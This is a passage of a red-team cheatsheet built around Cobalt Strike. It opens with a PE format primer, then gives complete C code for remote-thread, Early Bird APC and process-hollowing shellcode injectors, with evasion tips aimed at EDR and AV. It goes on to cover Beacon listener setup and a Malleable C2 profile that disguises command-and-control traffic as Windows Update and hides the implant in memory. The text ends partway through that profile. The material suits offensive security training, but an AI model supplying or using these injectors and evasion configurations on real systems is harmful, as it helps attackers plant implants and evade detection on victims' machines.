# CRTO Notes

Comprehensive quick-reference cheatsheet for red team operations using Cobalt Strike, covering C2 infrastructure, payload generation, defense evasion, initial access, persistence, privilege escalation, credential theft, lateral movement, pivoting, Kerberos abuse, ADCS exploitation, SCCM attacks, domain dominance, and forest trust attacks.

---

## 1. Malware Essentials


### 1.1 PE File Format


The **Portable Executable (PE)** format defines how Windows programs are structured on disk and loaded into memory. Both `.exe` and `.dll` files are PEs. Understanding this format is foundational for process injection and payload development.


#### 1.1.1 DOS Header


The **DOS header** (`IMAGE_DOS_HEADER`) is a fixed 64-byte structure at the start of every PE. Two members matter today.


| Member | Size | Description |
| --- | --- | --- |
| `e_magic` | 2-byte WORD | Always `4D 5A` (ASCII `MZ`). Marks the beginning of the PE. |
| `e_lfanew` | 4-byte LONG | Offset to the PE signature / NT headers. Always at file offset `0x3C`. |


A **DOS stub** sits between the DOS header and the NT headers. It prints "This program cannot be run in DOS mode" under MS-DOS. The modern Windows loader skips it by jumping to the offset stored in `e_lfanew`.


#### 1.1.2 NT Headers


The NT headers come in two variants: `IMAGE_NT_HEADERS` (32-bit) and `IMAGE_NT_HEADERS64` (64-bit). They start with a 4-byte PE signature (`50 45 00 00`, i.e. `PE\0\0`) that confirms the NT header was located correctly.


The **File Header** (`IMAGE_FILE_HEADER`) describes the PE at a high level.


| Member | Description |
| --- | --- |
| `Machine` | CPU architecture the PE targets (e.g., x86, x64, ARM). |
| `NumberOfSections` | Count of sections in the PE. |
| `SizeOfOptionalHeader` | Size of the optional header that follows. |
| `Characteristics` | Flags describing PE attributes (DLL, executable, etc.). |


The **Optional Header** (`IMAGE_OPTIONAL_HEADER32` / `IMAGE_OPTIONAL_HEADER64`) contains loader-critical fields.


| Member | Description |
| --- | --- |
| `Magic` | PE32 (32-bit) vs PE32+ (64-bit). |
| `AddressOfEntryPoint` | RVA of the PE entry point relative to the image base. |
| `ImageBase` | Preferred base address for loading the PE into memory. |
| `NumberOfRvaAndSizes` | Number of entries in the `DataDirectory` array. |
| `DataDirectory` | Array of `IMAGE_DATA_DIRECTORY` structures (imports, exports, resources, etc.). |


Each `IMAGE_DATA_DIRECTORY` entry has a `VirtualAddress` (start of the directory) and `Size`. The import directory, for example, lists the DLLs the PE depends on.


#### 1.1.3 PE Sections


Sections hold the actual data and code. Each is preceded by a section header.


| Section | Contents |
| --- | --- |
| `.text` | Executable code. |
| `.data` | Initialized data. |
| `.bss` | Uninitialized data. |
| `.rdata` | Read-only data. |
| `.rsrc` | Resources (icons, strings, version info). |


| Header Field | Description |
| --- | --- |
| `Name` | Section name (max 8 bytes). |
| `VirtualSize` | Size of the section when loaded into memory. |
| `VirtualAddress` | RVA of the section relative to the image base. |
| `SizeOfRawData` | Size on disk (may differ from virtual size due to padding). |
| `Characteristics` | Flags for memory permissions (R, RW, RX, etc.). |


### 1.2 Shellcode Pipeline


Most C2 frameworks ship their implant as a Windows DLL. Because loading a DLL from disk is unsuitable for many attack scenarios, the DLL is paired with an in-memory **loader** that resolves imports and relocations without touching disk. The loader + DLL combination is output as **shellcode** (a `.bin` file).


Shellcode cannot execute on its own. It must be injected into memory and given a thread. Frameworks also produce ready-to-run artifacts (`.exe`, `.dll`, `.ps1`) by embedding the shellcode inside a **shellcode runner** implemented in those formats.


| Artifact | Composition |
| --- | --- |
| `.bin` (shellcode) | Loader + implant DLL. |
| `.exe` / `.dll` / `.ps1` | Shellcode runner + embedded shellcode. |


### 1.3 Processes and Threads


A **program** is a compiled PE on disk. A **process** is a runtime container holding the resources of that program. Multiple instances of the same program run in separate, isolated processes.


#### 1.3.1 Process Creation APIs


| API | Purpose |
| --- | --- |
| `CreateProcessW` | Spawn a process with the caller's access token. |
| `CreateProcessAsUserW` | Spawn a process with an alternate access token. |
| `CreateProcessWithLogonW` | Spawn a process from plaintext credentials. |


All three call into the kernel function `NtCreateUserProcess`.


#### 1.3.2 Thread Creation


A **thread** holds CPU state (registers) and a call stack. Every process has at least one thread executing its entry point.


| API | Purpose |
| --- | --- |
| `CreateThread` | Create a thread in the calling process. |
| `CreateRemoteThread` | Create a thread in another process. |


Both call `CreateRemoteThreadEx`, which calls `NtCreateThreadEx`. The critical argument is the function pointer that serves as the thread's entry point.


#### 1.3.3 Virtual Memory


Each process has private virtual memory that the Windows memory manager maps to physical memory (and may page to disk). Memory is managed in pages: **small pages** are 4 KB (x86/x64); **large pages** are 2 MB (x86/x64).


| API Family | Use Case | Key Functions |
| --- | --- | --- |
| Virtual | General allocations (page-granular) | `VirtualAlloc`, `VirtualFree`, `VirtualProtect` |
| Heap | Sub-page allocations | `HeapAlloc`, `HeapReAlloc`, `HeapFree` |
| File Mapping | Map files into memory, share across processes | `CreateFileMappingA`, `MapViewOfFile` |


#### 1.3.4 Process Termination


| API | Scope | Behavior |
| --- | --- | --- |
| `ExitProcess` | Self only | Graceful: DLLs get `DLL_PROCESS_DETACH` notification before cleanup. |
| `TerminateProcess` | Another process | Forceful: threads killed immediately, no cleanup. May cause data loss. |


### 1.4 Access Tokens and Privileges


Every process receives a **primary access token** at creation, describing the security context of the user who started it (user SID, group SIDs, privileges). Actions taken by the process occur under this context.


Threads inherit the process token by default but can **impersonate** another user's token. Work performed by that thread then runs under the impersonated context.


#### 1.4.1 Access Checks


Every securable object (files, processes, threads) has a **DACL** (Discretionary Access Control List) specifying who has what access. When a caller acts on an object, Windows compares the caller's token against the DACL and grants or denies access.


#### 1.4.2 Dangerous Privileges


Privileges grant the right to perform system-level operations. They are assigned via GPO or `secpol` and must be explicitly enabled via `AdjustTokenPrivileges` before use. The callee verifies the privilege with `LsaEnumerateAccountRights`.


| Privilege | Impact |
| --- | --- |
| `SeDebugPrivilege` | Open handles to any process, including SYSTEM-owned. |
| `SeTakeOwnershipPrivilege` | Take ownership of any securable object. |
| `SeRestorePrivilege` | Replace any file on the system. |
| `SeLoadDriverPrivilege` | Load a device driver into the kernel. |
| `SeCreateTokenPrivilege` | Create arbitrary tokens with any SID, group, or privilege. |


Any user who can enable one of these privileges can effectively take full control of the machine.


### 1.5 P/Invoke for Win32 APIs


**Platform Invoke (P/Invoke)** allows C# code to call unmanaged Win32 API functions. Functions are declared with the `extern` keyword and `[DllImport]` attribute.


| Attribute / Parameter | Purpose |
| --- | --- |
| `[DllImport("kernel32.dll")]` | Specifies the unmanaged DLL containing the target function. |
| `SetLastError = true` | Enables `Marshal.GetLastWin32Error()` for error recovery. |
| `DefaultDllImportSearchPaths(System32)` | Prevents DLL hijacking by restricting search to System32. |
| `CharSet = CharSet.Ansi` | Marshal strings as UTF-8 for `*A` API variants. |
| `CharSet = CharSet.Unicode` | Marshal strings as UTF-16 for `*W` API variants. |


C# lacks Windows header files (`Windows.h`), so structs and enums like `PROCESS_ACCESS_RIGHTS` must be defined manually. Pre-made definitions are available at **pinvoke.net**.


| Access Right | Value | Description |
| --- | --- | --- |
| `PROCESS_TERMINATE` | `0x00000001` | Terminate the process. |
| `PROCESS_CREATE_THREAD` | `0x00000002` | Create a thread in the process. |
| `PROCESS_VM_OPERATION` | `0x00000008` | Perform memory operations (allocate, protect). |
| `PROCESS_VM_READ` | `0x00000010` | Read memory from the process. |
| `PROCESS_VM_WRITE` | `0x00000020` | Write memory to the process. |
| `PROCESS_QUERY_INFORMATION` | `0x00000400` | Query full process information. |
| `PROCESS_ALL_ACCESS` | `0x001FFFFF` | All possible access rights. |


#### Methodology


- [ ] Declare a P/Invoke signature for a Win32 API function

```csharp
[DllImport("kernel32.dll", SetLastError = true)]
[DefaultDllImportSearchPaths(DllImportSearchPath.System32)]
internal static extern IntPtr OpenProcess(
    PROCESS_ACCESS_RIGHTS dwDesiredAccess,
    bool bInheritHandle,
    int dwProcessId);
```

- [ ] Define the required enums and structs manually (or source from pinvoke.net)

```csharp
[Flags]
internal enum PROCESS_ACCESS_RIGHTS : uint
{
    PROCESS_VM_OPERATION  = 0x00000008,
    PROCESS_VM_READ       = 0x00000010,
    PROCESS_VM_WRITE      = 0x00000020,
    PROCESS_ALL_ACCESS    = 0x001FFFFF
}
```


### 1.6 Process Injection


**Process injection** (MITRE [T1055](https://attack.mitre.org/techniques/T1055/)) places untrusted code into a trusted process's address space. This can bypass defenses and inherit the target's security context. The general pattern is: allocate memory, write shellcode, execute via a thread or callback.


#### Methodology


- [ ] Self-inject with `VirtualAlloc` + `WriteProcessMemory` + `CreateThread`

```c
auto hMemory = VirtualAlloc(NULL, sizeof(shellcode),
    MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
WriteProcessMemory(GetCurrentProcess(), hMemory,
    &shellcode, sizeof(shellcode), &bytesWritten);
auto hThread = CreateThread(NULL, 0,
    (LPTHREAD_START_ROUTINE)hMemory, NULL, 0, &threadId);
WaitForSingleObject(hThread, INFINITE);
```

- [ ] Remote inject into another process by PID using `OpenProcess` + `VirtualAllocEx` + `CreateRemoteThread`

```c
auto hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
auto hMemory = VirtualAllocEx(hProcess, NULL, sizeof(shellcode),
    MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
WriteProcessMemory(hProcess, hMemory,
    &shellcode, sizeof(shellcode), &bytesWritten);
auto hThread = CreateRemoteThread(hProcess, NULL, 0,
    (LPTHREAD_START_ROUTINE)hMemory, NULL, 0, &threadId);
```

- [ ] Suspend + context swap to evade thread-creation scanning: create a thread in `CREATE_SUSPENDED` state pointing at a dummy function, sleep, then set `RIP` to the shellcode via `SetThreadContext` and resume

```c
auto hThread = CreateThread(NULL, 0,
    (LPTHREAD_START_ROUTINE)&dummy, NULL, CREATE_SUSPENDED, &threadId);
Sleep(5000);
CONTEXT ctx = { 0 };
ctx.ContextFlags = CONTEXT_ALL;
GetThreadContext(hThread, &ctx);
ctx.Rip = (DWORD64)hMemory;
SetThreadContext(hThread, &ctx);
ResumeThread(hThread);
```


#### 1.6.1 Complete Remote Process Injector


- [ ] Full remote injection with RW→RX memory protection

```c
auto hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);

auto hMemory = VirtualAllocEx(hProcess, NULL, sizeof(shellcode),
    MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
WriteProcessMemory(hProcess, hMemory,
    &shellcode, sizeof(shellcode), &bytesWritten);

DWORD oldProtect;
VirtualProtectEx(hProcess, hMemory, sizeof(shellcode),
    PAGE_EXECUTE_READ, &oldProtect);

auto hThread = CreateRemoteThread(hProcess, NULL, 0,
    (LPTHREAD_START_ROUTINE)hMemory, NULL, 0, &threadId);
WaitForSingleObject(hThread, INFINITE);
```


#### OPSEC


- `PAGE_EXECUTE_READWRITE` (RWX) memory is a strong indicator of injection; allocate as RW, write shellcode, then `VirtualProtect` to RX.
- `CreateRemoteThread` targeting cross-process handles triggers ETW events and Sysmon Event ID 8; prefer APC or callback-based execution.
- AV can scan new thread start addresses at creation time; suspended-thread + context swap adds a layer of indirection.


### 1.7 APC Injection


**Asynchronous Procedure Calls (APCs)** provide an alternative execution method. Instead of creating a new thread, an APC is queued on an existing thread. When that thread enters an alertable state (e.g., calls `SleepEx`, `WaitForSingleObjectEx`), the queued function runs.


#### Methodology


- [ ] Thread-walk the target process to find a valid thread ID, then queue the APC

```c
auto hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
THREADENTRY32 te = { 0 };
te.dwSize = sizeof(te);
Thread32First(hSnapshot, &te);
do {
    if (te.th32OwnerProcessID == pid) {
        threadId = te.th32ThreadID;
        break;
    }
    te.dwSize = sizeof(te);
} while (Thread32Next(hSnapshot, &te));
```

- [ ] Allocate, write shellcode, then queue with `QueueUserAPC`

```c
auto hThread = OpenThread(THREAD_ALL_ACCESS, FALSE, threadId);
QueueUserAPC((PAPCFUNC)hMemory, hThread, 0);
```

- [ ] Use the **Early Bird** technique to guarantee APC execution: spawn a process in `CREATE_SUSPENDED`, queue the APC on its primary thread, then resume

```c
CreateProcess(L"C:\\Windows\\System32\\cmd.exe", NULL,
    NULL, NULL, FALSE, CREATE_SUSPENDED, NULL,
    L"C:\\Windows\\System32", &si, &pi);
auto hMemory = VirtualAllocEx(pi.hProcess, NULL,
    sizeof(shellcode), MEM_COMMIT | MEM_RESERVE,
    PAGE_EXECUTE_READWRITE);
WriteProcessMemory(pi.hProcess, hMemory,
    &shellcode, sizeof(shellcode), &bytesWritten);
QueueUserAPC((PAPCFUNC)hMemory, pi.hThread, 0);
ResumeThread(pi.hThread);
```


#### 1.7.1 Complete Early Bird APC Injector


- [ ] Full Early Bird APC injection with RW→RX protection

```c
STARTUPINFO si = { sizeof(si) };
PROCESS_INFORMATION pi = { 0 };
CreateProcess(L"C:\\Windows\\System32\\cmd.exe", NULL,
    NULL, NULL, FALSE, CREATE_SUSPENDED, NULL,
    L"C:\\Windows\\System32", &si, &pi);

auto hMemory = VirtualAllocEx(pi.hProcess, NULL,
    sizeof(shellcode), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
WriteProcessMemory(pi.hProcess, hMemory,
    &shellcode, sizeof(shellcode), &bytesWritten);

DWORD oldProtect;
VirtualProtectEx(pi.hProcess, hMemory, sizeof(shellcode),
    PAGE_EXECUTE_READ, &oldProtect);

QueueUserAPC((PAPCFUNC)hMemory, pi.hThread, 0);
ResumeThread(pi.hThread);
```


#### OPSEC


- Standard APC injection has no guarantee the target thread will become alertable; the shellcode may never run.
- Queuing APCs on every thread in a process will crash it; use the Early Bird technique for reliability.
- Spawning a suspended process from an unusual parent can trigger parent-child process heuristics; choose a plausible child process for the context.


### 1.8 Process Hollowing


**Process hollowing** starts a process in a suspended state, unmaps the original PE from memory, and maps a new PE in its place. A lighter variant skips the unmapping step and overwrites the PE's entry point with shellcode. When the process resumes, its primary thread executes the injected code instead of the legitimate program.


#### Methodology


- [ ] Spawn target process in suspended state

```c
CreateProcess(L"C:\\Windows\\System32\\cmd.exe", NULL,
    NULL, NULL, FALSE, CREATE_SUSPENDED, NULL,
    L"C:\\Windows\\System32", &si, &pi);
```

- [ ] Locate the PEB and image base address via `NtQueryInformationProcess`

```c
PROCESS_BASIC_INFORMATION pbi = { 0 };
NtQueryInformationProcess(pi.hProcess,
    ProcessBasicInformation, &pbi, sizeof(pbi), &returnLength);
auto lpBaseAddress = (LPVOID)((DWORD64)(pbi.PebBaseAddress) + 0x10);
ReadProcessMemory(pi.hProcess, lpBaseAddress,
    &baseAddress, 8, &bytesRead);
```

- [ ] Parse the DOS header to find `e_lfanew`, read the NT headers, and calculate the entry point RVA

```c
ReadProcessMemory(pi.hProcess, baseAddress,
    &dHeader, sizeof(dHeader), &bytesRead);
auto lpNtHeader = (LPVOID)((DWORD64)baseAddress + dHeader.e_lfanew);
ReadProcessMemory(pi.hProcess, lpNtHeader,
    &ntHeaders, sizeof(ntHeaders), &bytesRead);
auto entryPoint = (LPVOID)((DWORD64)baseAddress +
    ntHeaders.OptionalHeader.AddressOfEntryPoint);
```

- [ ] Overwrite the entry point with shellcode and resume

```c
WriteProcessMemory(pi.hProcess, entryPoint,
    shellcode, sizeof(shellcode), &bytesWritten);
ResumeThread(pi.hThread);
```


#### 1.8.1 Complete Process Hollowing Injector


- [ ] Full entry-point overwrite hollowing

```c
STARTUPINFO si = { sizeof(si) };
PROCESS_INFORMATION pi = { 0 };
CreateProcess(L"C:\\Windows\\System32\\cmd.exe", NULL,
    NULL, NULL, FALSE, CREATE_SUSPENDED, NULL,
    L"C:\\Windows\\System32", &si, &pi);

PROCESS_BASIC_INFORMATION pbi = { 0 };
ULONG returnLength;
NtQueryInformationProcess(pi.hProcess,
    ProcessBasicInformation, &pbi, sizeof(pbi), &returnLength);

auto lpBaseAddress = (LPVOID)((DWORD64)(pbi.PebBaseAddress) + 0x10);
LPVOID baseAddress;
ReadProcessMemory(pi.hProcess, lpBaseAddress,
    &baseAddress, 8, &bytesRead);

IMAGE_DOS_HEADER dHeader;
ReadProcessMemory(pi.hProcess, baseAddress,
    &dHeader, sizeof(dHeader), &bytesRead);

auto lpNtHeader = (LPVOID)((DWORD64)baseAddress + dHeader.e_lfanew);
IMAGE_NT_HEADERS ntHeaders;
ReadProcessMemory(pi.hProcess, lpNtHeader,
    &ntHeaders, sizeof(ntHeaders), &bytesRead);

auto entryPoint = (LPVOID)((DWORD64)baseAddress +
    ntHeaders.OptionalHeader.AddressOfEntryPoint);

WriteProcessMemory(pi.hProcess, entryPoint,
    shellcode, sizeof(shellcode), &bytesWritten);
ResumeThread(pi.hThread);
```


#### OPSEC


- EDR hooks on `NtQueryInformationProcess` and `WriteProcessMemory` can detect the PE-parsing pattern; consider direct syscalls.
- The suspended process may appear in process listings with zero CPU time; resume promptly.
- Full hollowing (unmapping + remapping) changes the image section, which some EDRs detect by comparing in-memory vs on-disk PE content.


## 2. Cobalt Strike Primer


### 2.1 Architecture


Cobalt Strike is a command and control framework that provides a post-exploitation agent designed to simulate long-term embedded threat actors. It ships with built-in capabilities for initial compromise, privilege escalation, lateral movement, MITRE ATT&CK mapping, and reporting.


The framework consists of three core components that work together during an engagement.


| Component | Role |
| --- | --- |
| **Beacon** | Post-exploitation agent. Implemented as a Windows DLL, packaged into executables, PowerShell scripts, or position-independent shellcode. Communicates with the team server, fetches jobs, executes them, and returns results. |
| **Team Server** | Central controller and logging system. Stores engagement data, builds data models for reports, and serves as the backend for all Beacon communications. |
| **Client** | Operator GUI that connects to one or more team servers. Aggregates data across multiple servers into a single cohesive view of the engagement. |


#### 2.1.1 Distributed Operations


The standard deployment pattern uses dedicated team servers per engagement phase: initial access, post-exploitation, and persistence. If one channel is discovered and blocked, the others maintain access. a typical multi-server layout. The client consolidates listeners and sessions across all connected servers.


### 2.2 Listener Types


A listener defines the protocol and parameters for Beacon-to-team-server communication. Listeners fall into two categories: egress listeners that communicate directly through the network boundary, and peer-to-peer (P2P) listeners that route traffic through another Beacon.


| Category | Listener | Protocol | Description |
| --- | --- | --- | --- |
| Egress | HTTP/HTTPS | HTTP GET/POST | Beacon sends GETs to fetch tasks and POSTs to return results. Team server runs a built-in web server. |
| Egress | DNS | A / AAAA / TXT | Beacon communicates via DNS record lookups. Team server runs a built-in DNS server. Requires NS delegation. |
| P2P | SMB | Named pipe (port 445) | Beacon creates a named pipe; another Beacon connects and relays traffic to the team server. |
| P2P | TCP | TCP bind | Beacon binds a TCP port; another Beacon connects and relays traffic. Bind to `0.0.0.0` for lateral movement or `127.0.0.1` for privilege escalation. |


### 2.3 HTTP Listener Configuration


The HTTP listener has several configuration options that control how Beacon communicates with the team server, how it handles failures, and what security guardrails are applied.


| Setting | Purpose |
| --- | --- |
| **HTTP Hosts** | IP addresses or domains Beacon sends requests to. Can point directly to the team server or to a redirector (iptables, socat, Apache, NGINX). |
| **HTTP Host (Stager)** | Single host used by stager payloads to fetch the full stage. Can differ from the main HTTP hosts. |
| **HTTP Port (C2)** | Port Beacon connects to. Typically `80` or `8080` for HTTP. |
| **HTTP Port (Bind)** | Port the team server web server binds to. Set differently for port bending through a redirector. |
| **HTTP Host Header** | Propagated into the payload for domain fronting without hardcoding in the Malleable C2 profile. |
| **HTTP Proxy** | Override system proxy with hardcoded HTTP or SOCKS proxy. Not applied to stagers. |
| **Profile Variant** | Select a traffic variant if the loaded Malleable C2 profile defines multiple variants. |
| **Guardrails** | Prevent stageless payloads from executing unless criteria match: IP address, username, hostname, or domain name. |


#### 2.3.1 Host Rotation Strategies


When multiple HTTP hosts are configured, the rotation strategy controls how Beacon distributes requests. This resists frequency analysis and provides resilience if hosts are blocked.


| Strategy | Behavior |
| --- | --- |
| `round-robin` | Loops through hosts top-to-bottom; one request per host before cycling. |
| `random` | Randomly selects a host for each request. |
| `failover-x` | Uses the same host until *x* consecutive failures, then moves to the next. |
| `failover-m/h/d` | Uses the same host until continuous failures over minutes/hours/days, then moves on. |
| `rotate-m/h/d` | Like round-robin, but each host is used for the given time period before advancing. |


#### 2.3.2 Max Retry Strategy


Controls Beacon self-destruct when all HTTP hosts become unreachable. Syntax: `exit-[max_attempts]-[increase_attempts]-[duration][m/h/d]`.


| Parameter | Meaning |
| --- | --- |
| `max_attempts` | Consecutive failures before Beacon exits. |
| `increase_attempts` | Consecutive failures before Beacon increases its sleep time. |
| `duration` | New sleep time in minutes, hours, or days. |


Example: `exit-50-25-1h` increases sleep to 1 hour after 25 failures, then exits at 50 failures. Setting `none` makes Beacon run indefinitely.


### 2.4 DNS Listener Configuration


The DNS listener requires NS record delegation so the team server is authoritative for one or more subdomains. DNS Beacons do not transmit metadata on initial check-in due to limited bandwidth; they appear as empty "ghost" sessions with a black monitor icon until tasked. the DNS listener configuration panel.


#### Methodology


- [ ] Force DNS Beacon to transmit its metadata

```bash
checkin
```

- [ ] Override the default DNS resolver with a custom one by entering its IP or hostname in the DNS resolver field of the listener configuration.


### 2.5 P2P Listener Configuration


P2P listeners do not bind on the team server. They serve as templates for payload generation. The resulting Beacons must be linked to an egress Beacon to relay traffic. Figures 5 and 6 show the SMB and TCP listener dialogs.


| Listener | Default | Notes |
| --- | --- | --- |
| SMB | Pipe name: `msagent_##` (`##` = random hex) | Must not clash with existing pipe names. Multiple SMB listeners with different pipe names are supported. |
| TCP | Binds on configured C2 port | Bind to `0.0.0.0` for lateral movement; `127.0.0.1` for local privilege escalation. Multiple TCP listeners with different ports are supported. |


### 2.6 Reflective Loaders


Beacon is implemented as a DLL paired with a reflective loader that maps it into memory. Two loader styles exist in Cobalt Strike's history.


| Loader Style | Origin | Characteristics |
| --- | --- | --- |
| **Stomped (Legacy)** | Stephen Fewer's ReflectiveLoader | DLL exports `ReflectiveLoader`. A shellcode stub overwrites the DOS header to jump to the loader in the `.text` section. Requires the PE to export its own loading function. |
| **Prepended (4.11+)** | DoublePulsar (NSA/Shadow Brokers) | Loader is prepended to the PE. No DOS header modification. Can load any PE. Supports encoding, encryption, and compression of the PE payload. |


The prepended loader is more stealthy and flexible: no shellcode stub in the DOS header, no export requirement, and the PE itself can be obfuscated arbitrarily as long as the loader handles the deobfuscation.


### 2.7 Staged vs Stageless Payloads


Payload staging uses a small program (stager, ~890 bytes) to fetch and execute the full payload (stage, ~307 KB) over a secondary channel. This bypasses exploit size constraints but introduces trade-offs.


| Attribute | Staged (Stager) | Stageless |
| --- | --- | --- |
| Size | ~890 bytes | ~307,200 bytes |
| Encryption | No team server public key; no metadata encryption | Embeds the team server public key; encrypts metadata and uses per-session AES keys |
| Memory | Uses RWX memory (no room for RW-then-RX flip) | Allocates RW, then flips to RX before execution |
| MITM Risk | Susceptible to hijacking at first execution | Not susceptible; validates team server identity |
| Guardrails | Not supported | Supported (IP, username, hostname, domain) |


#### OPSEC


- RWX memory in stagers is anomalous in most processes — prefer stageless payloads when size permits.
- Stagers lack server authentication — an adversary on the network can intercept and replace the stage.
- Stageless payloads support guardrails that prevent execution outside the target environment, reducing risk of payload analysis in sandboxes.


### 2.8 Payload Generation


Beacon payloads are generated from the `Payloads` menu. the generation pipeline: listener configuration is patched into the Beacon DLL, options such as syscalls are enabled, the reflective loader is prepended (customizable via the `BEACON_RDLL_GENERATE` Aggressor hook), and the result is output as raw shellcode or patched into an artifact template.


| Payload Format | Description |
| --- | --- |
| **HTML Application** (`.hta`) | HTML + VBScript. Methods: drop exe stager to disk, PowerShell stager in memory, or VBA macro via `Excel.Application` COM. Always x86. |
| **MS Office Macro** | VBA macro for pasting into an Office document. Always x86. |
| **Stager Payload Generator** | Source code output (C, Python, etc.) equivalent to `msfvenom`. No guardrails support. |
| **Stageless Payload Generator** | Same as stager generator but with additional options: exit function and syscall mode. |
| **Windows Executable (Stager/Stageless)** | Pre-built EXE, Service EXE (for SCM), or DLL (exports for `rundll32`/`regsvr32`). Can be code-signed. |
| **Generate All Payloads** | Generates all stageless variants for every listener in both x86 and x64. |


#### 2.8.1 Stageless Payload Options


| Option | Values | Guidance |
| --- | --- | --- |
| Exit Function | `ExitProcess` (xprocess), `ExitThread` (xthread) | Use xthread when injected into an existing process. Use xprocess when running in a process you launched. |
| Syscalls | `Direct`, `Indirect` | Direct calls the `Nt*` function directly. Indirect jumps to the appropriate instruction within the `Nt*` function. |


### 2.9 Interacting with Beacon


New sessions appear in the Event Log and in either the table or graph view. Double-click a row or right-click and select **Interact** to open a Beacon console tab.


| Column | Description |
| --- | --- |
| `external` | External IP resolved by the Cobalt Strike web server (not sent by Beacon). |
| `internal` | Internal IP of the host. |
| `listener` | Name of the egress listener in use. |
| `user` | Username the Beacon process runs as. Asterisk (*) appended for high-integrity. |
| `computer` | Hostname of the target. |
| `process` | Name of the hosting process. |
| `pid` | Process ID. |
| `arch` | x64 or x86. |
| `last` | Time since last check-in (ms/s/m/h/d). |
| `sleep` | Current sleep interval. |
| `note` | Operator-defined notes. |


Blue monitor icon = medium integrity (standard user). Red monitor icon with asterisk = high integrity (local admin or SYSTEM). Black monitor icon = DNS ghost session (no metadata yet).


#### Methodology


- [ ] List available Beacon commands

```bash
help
```

- [ ] Get detailed help for a specific command

```bash
help getuid
```

- [ ] Task the Beacon (commands queue until next check-in)

```bash
getuid
```

- [ ] Clear the pending job queue

```bash
clear
```


#### 2.9.1 Session Graph View


The graph view shows the relationship between egress and P2P Beacons. The firewall icon with a dashed line represents egress Beacons talking to the team server. Solid lines represent P2P links.


| Line Style | Protocol |
| --- | --- |
| Dashed green | HTTP/HTTPS |
| Dashed yellow | DNS |
| Solid yellow | SMB |
| Solid green | TCP |


Right-click the background to change layout (default: Tree > Left). Right-click a Beacon node for the same interaction menu as the table view.


### 2.10 Malleable C2 Profiles


Malleable C2 profiles control Beacon's network and in-memory indicators. For HTTP traffic, the profile defines URLs, request methods, headers, cookies, body format, and metadata encoding. Traffic can be dressed to impersonate legitimate services or known malware families.


#### 2.10.1 Profile Directives


| Block | Purpose |
| --- | --- |
| `http-get` | Defines indicators for HTTP GET requests (task retrieval). |
| `http-post` | Defines indicators for HTTP POST requests (result submission). |
| `set uri` | URI path. Requests to non-matching URIs return 404. |
| `client > parameter` | Key-value pairs appended as URL parameters. |
| `client > metadata` | Beacon identity data. Transformed (netbios, base64, mask/XOR), then placed in a URI parameter, header, or cookie. |
| `server > output` | Team server response formatting. Data can be prepended/appended before the `print` terminator. |


#### 2.10.2 Complete Profile Template


The profile below incorporates sleep masking, module stomping, RWX avoidance, and HTTP traffic mimicking Microsoft Update. Each block is annotated with its OPSEC purpose.


- [ ] Set global options (sleep, jitter, user-agent, staging)

```bash
set sleeptime "45000";          # 45-second base sleep
set jitter     "33";            # ±33% variance — breaks timing analysis
set maxdns     "255";
set useragent  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0";
set host_stage "false";         # Stage payloads via a separate listener, not this profile
```

- [ ] Configure the `stage` block for in-memory evasion

```bash
stage {
    set userwx       "false";              # Never allocate RWX — alloc RW, flip to RX before exec
    set sleep_mask   "true";               # XOR-encrypt Beacon in memory during sleep intervals
    set stomppe      "true";               # Zero the MZ/PE header after loading
    set obfuscate    "true";               # Obfuscate Beacon's import table
    set cleanup      "true";               # Free loader memory after Beacon executes
    set smartinject  "true";               # Borrow PE header from a legitimate loaded DLL
    set allocator    "NtMapViewOfSection"; # Map a section object instead of VirtualAlloc

    # Module stomping — overwrite a rarely-used DLL's memory region
    set module_x64   "xpsservices.dll";
    set module_x86   "xpsservices.dll";

    # Replace Beacon strings visible in heap/memory dumps
    stringReplace "ReflectiveLoader"  "MicrosoftUpdate";
    stringReplace "beacon.dll"        "cryptbase.dll";
    stringReplace "BeaconJitter"      "TimerResolution";

    transform-x64 {
        prepend "\x90\x90\x90\x90";        # NOP sled before Beacon
    }
    transform-x86 {
        prepend "\x90\x90\x90\x90";
    }
}
```

- [ ] Configure the `process-inject` block for remote injection

```bash
process-inject {
    set startrwx         "false";  # Allocate RW, flip to RX
    set userwx           "false";
    set bof_reuse_memory "true";   # Reuse BOF memory allocations
    min_alloc            "16384";  # Minimum 16 KB allocation

    transform-x64 {
        prepend "\x90\x90";
    }
    transform-x86 {
        prepend "\x90\x90";
    }

    execute {
        CreateThread "ntdll!RtlUserThreadStart+0x1000";  # Offset avoids entry point heuristics
        NtQueueApcThread-s;                              # Early-bird APC
        CreateRemoteThread;
        RtlCreateUserThread;
    }
}
```

- [ ] Shape HTTP-GET traffic to resemble Windows Update cabinet file requests

```bash
http-get {
    set uri "/v10/windowsupdate/redir/wuredir.cab /updates/v6/windowsupdate/selfupdate/AU/x86/win/0 /windowsupdate/v6/vistadefault.aspx";
    set verb "GET";

    client {
        header "Accept"                    "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8";
        header "Accept-Language"           "en-US,en;q=0.5";
        header "Accept-Encoding"           "gzip, deflate, br";
        header "Connection"                "keep-alive";
        header "Upgrade-Insecure-Requests" "1";
        header "Cache-Control"             "no-cache";
        header "Pragma"                    "no-cache";

        metadata {
            base64url;
            prepend "MUID=";    # Microsoft Update client ID format
            header "Cookie";
        }
    }

    server {
        header "Content-Type"           "application/octet-stream";
        header "Content-Disposition"    "attachment; filename=wuredirca.cab";
        header "X-Content-Type-Options" "nosniff";
        header "Cache-Control"          "no-cache, no-store";
        header "Server"                 "Microsoft-IIS/10.0";
        header "X-Powered-By"           "ASP.NET";

        output {
            base64url;
            print;
        }
    }
}
```

- [ ] Shape HTTP-POST traffic for result submission

```bash
http-post {
    set uri  "/v10/windowsupdate/selfupdate /windowsupdate/v6/clientdiagnostics";
    set verb "POST";

    client {
        header "Content-Type"    "application/x-www-form-urlencoded";
        header "Accept"          "application/json, text/plain, */*";
        header "Accept-Encoding" "gzip, deflate, br";
        header "Connection"      "keep-alive";
        header "Cache-Control"   "no-cache";

        id {
            base64url;
